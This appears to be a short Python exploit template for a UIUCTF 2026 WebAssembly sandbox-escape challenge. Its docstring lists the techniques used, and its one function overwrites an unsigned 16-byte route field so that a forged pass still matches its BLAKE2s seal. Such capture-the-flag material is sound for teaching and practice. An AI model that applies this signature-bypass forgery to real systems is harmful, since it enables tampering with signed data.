#!/usr/bin/env python3
"""
Challenge: Sparxie: Vanishing Encore (UIUCTF 2026)
Category: Pwn / WebAssembly Sandbox Escape (201 pts)
Technique:
  - BLAKE2s Signature Scope Gap: Archive seal covers header[8:16] || body[0:28], omitting 16-byte route field
  - Deduplication Logic Flaw: Groups clips by (owner, offset, length) coordinates rather than object identity
  - Deterministic LIFO Allocator: Reuses freed page for queue metadata
  - Pure Lua In-Sandbox Cryptographic Witness Forgery
  - Call into host: sparxie_redeem()
"""

import struct

def forge_relay_pass(original_archive_pass_bytes, new_route_bytes):
    """
    Overwrites the unsealed 16-byte route field while keeping
    the original BLAKE2s signature valid.
    """
    data = bytearray(original_archive_pass_bytes)
    assert len(new_route_bytes) == 16, "Route field must be exactly 16 bytes"
    # Route offset starts after the sealed 8-byte header slice
    ROUTE_OFFSET = 16
    data[ROUTE_OFFSET:ROUTE_OFFSET+16] = new_route_bytes
    return bytes(data)

if __name__ == "__main__":
    print("[*] Sparxie WASM Route Forgery Exploit Template Loaded.")
